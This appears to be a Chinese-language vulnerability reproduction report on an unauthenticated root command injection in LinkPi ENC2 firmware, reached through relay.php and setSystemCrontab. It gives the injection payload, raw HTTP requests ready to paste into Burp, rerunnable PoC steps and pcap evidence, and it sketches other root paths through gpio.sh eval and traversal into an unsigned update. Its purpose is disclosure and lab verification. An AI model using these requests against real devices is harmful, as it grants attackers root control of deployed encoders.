# VULN-relay-systemcrontab-cmd-injection —— LinkPi ENC2 20260930 `/link/relay.php` → `System::setSystemCrontab` 未认证命令注入（`time`/`day` 拼进 `sed` 命令的 `exec()` → root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC2（HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:7a46fd63a3ae2a8774f7387ef156aa8310e6b8ccec33344009f08ef67eb855be`）
- 发现来源：本轮自审（`/link/webflex/link/ctx/system.php` 的 `setSystemCrontab`，
  `relay.php` 未认证可达）
- 漏洞组件：`/link/webflex/link/ctx/system.php` 的 `setSystemCrontab($param)` 第 32–45 行
  （`exec` 在第 41 行），经 `/link/webflex/link/relay.php` 未认证调用
- 根因：
  1. `/link/webflex/link/relay.php`（无鉴权派发器，CVE-2026-155911 入口）把请求 JSON 的
     `url` 反射派发到任意 `Link\Ctx\*` 类方法、`data` 原样作为参数：
     `url = "system/setSystemCrontab"` → `Link\Ctx\System::setSystemCrontab($param)`。
  2. `setSystemCrontab` 把 `time`/`day` 字段直接串进 shell 命令字符串再 `exec()`：

         $cron = '0 ' . $param['time'] . ' * * ' . $param['day'];
         exec("sed -i '1s/.*/".$cron." \/link\/shell\/reboot.sh/' /var/spool/cron/crontabs/root");

     `$cron` 落在单引号 shell 词内部；`time` 里放一个 `'` 即可闭合单引号，其余部分被当
     shell 解析。PoC 用

         time = x' ; id > /link/config/<probe> ; cat /proc/net/tcp > /link/config/<src> ; echo '

     实际执行：

         sed -i '1s/.*/0 x' ; id > /link/config/<probe> ; cat /proc/net/tcp > /link/config/<src> ; echo ' * * 1 /link/shell/reboot.sh/' /var/spool/cron/crontabs/root

     `sed` 因表达式被截断报错（不影响），随后 `;` 后的命令以 **root** 执行
     （php-fpm 以 `-R` root 运行）。`day` 字段同样是未过滤入串（未另测）。
- 触发（全部经 nginx 80 端口、未认证，一条请求同步生效）：
  `POST /link/relay.php`
  `{"url":"system/setSystemCrontab","data":{"time":"x' ; id > /link/config/<probe> ; cat /proc/net/tcp > /link/config/<src> ; echo '","day":"1"}}`
- 可观察现象（本次实测）：
  - 对照 1：`GET /dashboard.php` → 302 `/login.php`
  - 对照 2：触发前 `GET /config/cron_<hex>.txt` → **404**
  - 触发：`POST /link/relay.php` → 200
    `{"data":"","status":"success","msg":"保存成功"}`
  - 验证：`GET /config/cron_606acd1f.txt` → **200** `uid=0(root) gid=0(root) groups=0(root),1001(audio)`
  - 来源：同一注入命令写出的 `/proc/net/tcp` 快照中 `:80` 有 `192.168.65.1` 的
    ESTABLISHED 连接（非回环）
  - 对照 3：触发后 `GET /dashboard.php` → 仍 302
- 证据：`evidence/VULN-relay-systemcrontab-cmd-injection.pcap`（86 帧，见 §5）、
  `poc/VULN-relay-systemcrontab-cmd-injection.py`、本报告
- 估计严重度：CWE-78（OS 命令注入）→ root RCE，CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**

## 2. 前置条件与边界

- 需要的运行状态：仅 nginx + php-fpm（本镜像 `entry.sh` 已起，`/link/webflex` 为 webroot，
  php-fpm 以 `-R` root 运行）。**无需**任何 daemon/watcher/重启：`exec()` 在该 relay
  请求内同步执行。
- 需要的文件：`/var/spool/cron/crontabs/root` 存在（镜像里 6 字节 `\n\n\n`）。
  `sed -i` 因截断表达式会报错，但 `;` 之后的注入命令照常执行。
- 真实攻击链：单次未认证 HTTP 请求即得 root 命令执行；不需登录、不需会话。
- 与已交付条目的关系：
  - 与 CVE-2026-155911（`relay.php` → `Root::delResFile` 的 `exec('rm ...')`）及
    `VULN-relay-saveconfigfile-filewrite-rce`（`Conf::saveConfigFile` 文件写）、
    `VULN-relay-updaterecordfilesname-traversal-rce`（`Root::updateRecordFilesName`）
    共用 `relay.php` 未认证派发器，但**方法、sink、输入字段都不同**：本条是
    `System::setSystemCrontab` 的 `sed` 命令字符串拼接。
  - `REPORT-VULN-uploadconf-tzselect-rce.md` 的 `uploadConf.php` 只在该上传端点里
    `cp -a /link/config/auto/root.cron /var/spool/cron/crontabs/root`；本条不需要上传，
    直接经 relay 注入 `setSystemCrontab`。
- 同文件同类（同一轮审计看到，未逐一实测、不另立条）：
  - `setPushCrontab`：`$cron = intval(..).' '.intval(..).' * * '.$start['day']` →
    `start.day`/`stop.day` 未经 intval，同样可闭合单引号（同类）。
  - `setSystemTime`（`time1`/`time2` 直接拼进 `exec("/link/bin/rtc ...")`）、
    `systemNetTest`（`exec('ping '.$param.' -c1 -W 1')`）、`startHelp`（`helpCode`
    拼进 `exec`）——同文件其它拼接点，属 WEB/PHP 面（本轮只实测 crontab 字段）。
- 未测：真机 crond 是否真的装载被改写的 crontab（对本条 RCE 不必要，注入已在 `exec` 内完成）；
  `day` 字段的注入（`time` 已证）；`setPushCrontab` 等同类点。

## 3. 复现环境

- 固件/镜像（ENC2 20260930）：
  - 固件 zip sha256 `cf6a085a4e20d24c71d0e7503679e89387117c6ca2ec0040d9f825809aae9f59`；
    `rootfs.img` sha256 `b4e64cde528e01891c0be4c4f639727f4610abb23de42ae279295dc585e8e146`
  - 镜像 `linkpi-enc2:20260930`，digest
    `sha256:7a46fd63a3ae2a8774f7387ef156aa8310e6b8ccec33344009f08ef67eb855be`
  - `docker run -itdP` 只发布 80/tcp（宿主机随机端口，本轮为 57223）；nginx/1.22.1、PHP/8.0.28、
    php-fpm `-R`（root）
- 本轮改动：无（镜像未改，不需要 docker exec / watcher）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc2_20260930 linkpi-enc2:20260930
PORT=$(docker port linkpi_enc2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/dashboard.php -> 302
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-systemcrontab-cmd-injection.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-systemcrontab-cmd-injection \
    --capture-port "$PORT" --iface lo0 --timeout 90 --project .
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（每次运行随机 `<probe>`/`<src>` 名；除 §5 注明的 keep-alive 连接外，
每个请求都带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | 打开 `Connection: keep-alive` 的 `GET /dashboard.php` 并保持（来源证据） | 302 |
| 2 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 3 | `GET /config/cron_<hex>.txt` | 404（对照） |
| 4 | `POST /link/relay.php` `system/setSystemCrontab`（`time` 内含 `'` 逃逸） | 200 `status: success` |
| 5 | 轮询 `GET /config/cron_<hex>.txt`（每 0.3s，≤20s） | 立即 200，`uid=0(root)` |
| 6 | `GET /config/cron_src_<hex>.txt` | 200，ESTABLISHED `172.17.0.21:80 <- 192.168.65.1:<port>` |
| 7 | `GET /dashboard.php` | 仍 302 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-d0398f33af04a434c0f9ae53
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=f4ccf0eb6159ac6910394c53619ec658; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/cron_<hex>.txt` → 404

```http
GET /config/cron_606acd1f.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-d0398f33af04a434c0f9ae53
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：未认证 `POST /link/relay.php` → `system/setSystemCrontab`，`time` 拼 `x' ; id > … ; echo '`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 174
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-d0398f33af04a434c0f9ae53
Connection: close

{"url": "system/setSystemCrontab", "data": {"time": "x' ; id > /link/config/cron_606acd1f.txt ; cat /proc/net/tcp > /link/config/cron_src_a17b2d35.txt ; echo '", "day": "1"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=13a833205f5ec1e40ce6cae7e430c117; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 4 步：读回：`GET /config/cron_<hex>.txt` → `uid=0(root)`

```http
GET /config/cron_606acd1f.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-d0398f33af04a434c0f9ae53
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 5 步：来源：`GET /config/cron_src_<hex>.txt`

```http
GET /config/cron_src_a17b2d35.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-d0398f33af04a434c0f9ae53
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   8: 150011AC:0050 0141A8C0:8C87 01 00000000:00000000 00:00000000 00000000     0        0 453005303 1 00000000f6eab9c0 20 4 30 10 -1
  10: 0100007F:2328 0100007F:D114 01 00000000:00000008 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-relay-systemcrontab-cmd-injection.pcap`：**86 帧**；sha256 `513af5bb652a7438c619be67067e1ed106e691f3704315b1619c004adcc0f5c8`
- nonce：`RV-d0398f33af04a434c0f9ae53`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 头 **6** 处，等于本次 PoC 给出的带 nonce 请求数，证明抓包来自本次运行）
- 抓包：iface `lo0`，filter `tcp port 57223`（宿主发布端口）
- 逐帧（`tshark` 复核；7 个 HTTP 请求、7 条 TCP 会话、共 86 帧）：
  - 帧 5 `GET /dashboard.php` → 帧 7（`302`）
  - 帧 13 `GET /dashboard.php` → 帧 15（`302`）
  - 帧 25 `GET /config/cron_606acd1f.txt` → 帧 27（`404`）
  - 帧 38 `POST /link/relay.php` → 帧 41（`200`）
  - 帧 51 `GET /config/cron_606acd1f.txt` → 帧 53（`200`）
  - 帧 63 `GET /config/cron_src_a17b2d35.txt` → 帧 65（`200`）
  - 帧 79 `GET /dashboard.php` → 帧 81（`302`）

### 5.2 关键响应 / 日志

- relay 响应：`{"data": "", "status": "success", "msg": "保存成功"}`
- 注入的 `time` 字段：
  `x' ; id > /link/config/cron_606acd1f.txt ; cat /proc/net/tcp > /link/config/cron_src_a17b2d35.txt ; echo '`
- 读回 `GET /config/cron_606acd1f.txt`（200）：`uid=0(root) gid=0(root) groups=0(root),1001(audio)`
- 来源：`GET /config/cron_src_a17b2d35.txt` → `172.17.0.21:80 <- 192.168.65.1:35975`
  （另有 hold 连接 `192.168.65.1:27536`）
- 容器内 `/var/spool/cron/crontabs/root` 原始内容 `\n\n\n`（6 字节）；注入请求后
  `exec` 的 `sed -i` 因表达式被截断报错，`cp -a … /link/config/auto/root.cron` 仍执行

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | 触发前 `GET /config/<probe>.txt` | 404 | 404 |
| 触发 | `POST /link/relay.php` `system/setSystemCrontab` | 200 `success` | 200 |
| 验证 | 触发后 `GET /config/<probe>.txt` | 200 含 `uid=0(root)` | 200 命中 |
| 来源 | 注入命令写 `/proc/net/tcp` | 非回环 ESTABLISHED :80 | `192.168.65.1` |
| 对照 3 | 触发后 `GET /dashboard.php` | 仍 302 | 302 |

## 7. 本轮其他已测候选（第八轮，未出条目的）

> 说明：本节候选来自 ENC1 20260930 同源代码面的上一轮审计记录；ENC2 本轮未对该节各项逐条重测，本节不作为本条结论的依据。

- **gpio.sh 的 `sysfs` 分支（`gpio.type=sysfs`）**：与已交付
  `VULN-gpiosh-eval-hardware-cmd-injection` 是**同一 eval sink**（`sysfsGPIO()` 第 34 行
  `eval "\`jget gpio.mux\` > /dev/null"`，同 `gpio.mux` 字段、同输入、同文件），不是独立 sink。
  容器内等价实测：未认证写 `hardware.json`（`type=sysfs`、`index=1`、`mux=<payload>`）→
  起 `gpio.sh` → `GET /config/gpio_sysfs_probe.txt` → 200 `uid=0(root)`（/sys/class/gpio
  不存在只报错，不影响 eval）。`gpio.dir` 仅在 `himmGPIO()` 里 eval，同为该 eval sink，
  未另测。**不另立条**。
- **update.sh 的 `mode=bundle`（USB）路径**：未认证写
  `{"url":"conf/saveConfigFile","data":{"path":"../root/usb/bundle.bin", ...}}`
  （relay 的 `"/link/" . $path` 拼接 + `..` 穿越，`/root/usb` 存在）→ 容器内实测
  `sh /link/shell/update.sh bundle` → `md5` 未在 `checksum.list` → `cp → /link/update/update.tar`
  → `need_upt=true` → `tar -xof … -C /` → `runOnce.sh` 执行 → `uid=0(root)`。
  与已交付 `VULN-update-unsigned-tar-runonce-rce` **同一 sink**（`update.sh` 的 tar 解包 +
  `runOnce.sh`），只是另一条触发路径（`filesystem.sh` 开机调 `update.sh bundle`），
  **不另立条**；修复时需同时覆盖 `update` 与 `bundle` 两个分支。
- **`/link/shell/util/*.sh` 与其余脚本**：`func.sh`（`jq` 包装、`fw_printenv` 解析、
  `locatePart`）、`hardware.sh`（`jget` 变量）、`rpcclient.sh`（拼 JSON 发 nc/wget）——
  无 `eval`、无 `sh -c`、无未引号拼入命令位置；`cron.sh` 读 `ntp.json` 的 `server` 后用
  `ntpd -p $server`（无引号展开，不做元字符解析，非注入）；`/link/config/auto/root.cron`
  只被 `uploadConf.php`（已交付 `VULN-uploadconf-tzselect-rce` 端点）和 `setSystemCrontab`
  自身复制/生成。**本轮的 crontab 注入点就是 `system.php` 的 `setSystemCrontab`**（见 §1）。
- `system.php` 其它同类拼接点（`setPushCrontab` 的 `day`、`setSystemTime` 的 `time1/time2`、
  `systemNetTest` 的 `$param`、`startHelp` 的 `helpCode`）为 PHP/WEB 面，本轮未测。

## 8. 参考

- 固件 `/link/webflex/link/ctx/system.php`（`setSystemCrontab` 第 32–45 行，`exec` 第 41 行）、
  `/link/webflex/link/relay.php`
- `/usr/nginx/conf/web.conf`（`location /config/ { alias /link/config/; }`）
- `REPORT-CVE-2026-155911.md`（镜像/固件环境、relay 入口）、
  `REPORT-VULN-relay-saveconfigfile-filewrite-rce.md`、`REPORT-VULN-uploadconf-tzselect-rce.md`
  （`uploadConf` 的 root.cron 复制）
